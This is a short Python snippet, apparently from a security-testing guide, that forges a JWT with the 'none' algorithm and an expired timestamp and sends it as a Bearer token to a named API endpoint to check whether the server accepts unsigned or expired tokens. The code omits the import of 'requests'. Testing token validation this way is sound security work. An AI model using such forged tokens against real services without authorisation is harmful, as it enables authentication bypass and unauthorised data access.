import jwt

# Assume we have a decoded JWT payload
payload = {
    "sub": "user123",
    "exp": 1000000000  		# A date long expired
}

# Re-sign the token if needed (testing unsigned or "none" algorithm JWTs can also reveal vulnerabilities)
new_token = jwt.encode(payload, "", algorithm="none")

headers = {"Authorization": f"Bearer {new_token}"}
response = requests.get("https://api.snowcapcyber.azure-api.net/secure-data", headers=headers)

print("Status Code:", response.status_code)
